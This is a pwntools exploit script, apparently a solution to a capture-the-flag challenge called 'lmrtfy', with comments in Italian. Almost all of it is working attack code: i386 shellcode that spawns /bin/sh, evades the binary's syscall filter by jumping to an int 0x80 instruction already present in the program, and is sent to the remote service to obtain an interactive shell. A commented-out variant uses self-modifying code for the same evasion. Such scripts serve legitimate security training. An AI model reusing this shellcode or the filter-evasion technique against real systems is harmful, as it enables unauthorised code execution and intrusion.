#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template lmrtfy
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'lmrtfy')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("lmrtfy.challs.cyberchallenge.it", 9124)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No

''' Self Modyfing code per aprirsi una shell (non funziona)
shellcode = asm(f"""
    /* Costruisco "/bin//sh" sullo stack */
    xor eax, eax
    push eax            /* null terminator */

    mov edx, {sh_hex}   /* "//sh" */
    push edx
    mov edx, {bin_hex}  /* "/bin" */
    push edx

    mov ebx, esp        /* ebx -> "/bin//sh" */
    xor ecx, ecx        /* argv = NULL */
    xor edx, edx        /* envp = NULL */

    /* execve via self-modifying code (evade int 0x80 / syscall) */
    mov eax, 0x0b

    call next
next:
    pop edi
    add edi, (finta_syscall - next)
    inc byte ptr [edi]      /* 0x0e -> 0x0f */
    inc byte ptr [edi+1]    /* 0x04 -> 0x05 ... ma int80h usa 0x0f 0x80! */

finta_syscall:
    .byte 0x0e
    .byte 0x7f          /* 0x7f + 1 = 0x80 --> int 0x80 */
""")
'''


sh_hex  = hex(int.from_bytes(b'//sh', byteorder='little'))  # 0x68732f2f
bin_hex = hex(int.from_bytes(b'/bin', byteorder='little'))  # 0x6e69622f

int80_addr = next(exe.search(b'\xcd\x80'))  # Cerco un 80h già nel binario stesso per saltarci senza doverlo scrivere
print(hex(int80_addr))

shellcode = asm(f"""
    /* Costruisco "/bin//sh" sullo stack */
    xor eax, eax
    push eax

    mov edx, {sh_hex}
    push edx
    mov edx, {bin_hex}
    push edx

    mov ebx, esp
    xor ecx, ecx
    xor edx, edx
    mov eax, 0x0b

    /* Pulizia registri */
    xor esi, esi
    xor edi, edi
    xor ebp, ebp

    /* Salta a int 0x80 già presente nel binario */
    push {int80_addr}
    ret
""")

if b'\x0a' in shellcode:
    print("PROBLEMA: shellcode contiene 0x0a (newline)!")
    print(f"Posizione: {[hex(i) for i, b in enumerate(shellcode) if b == 0x0a]}")

print(f"Shellcode length: {len(shellcode)}")

io = start()

io.sendafter(b"like to run?",shellcode)


io.interactive()

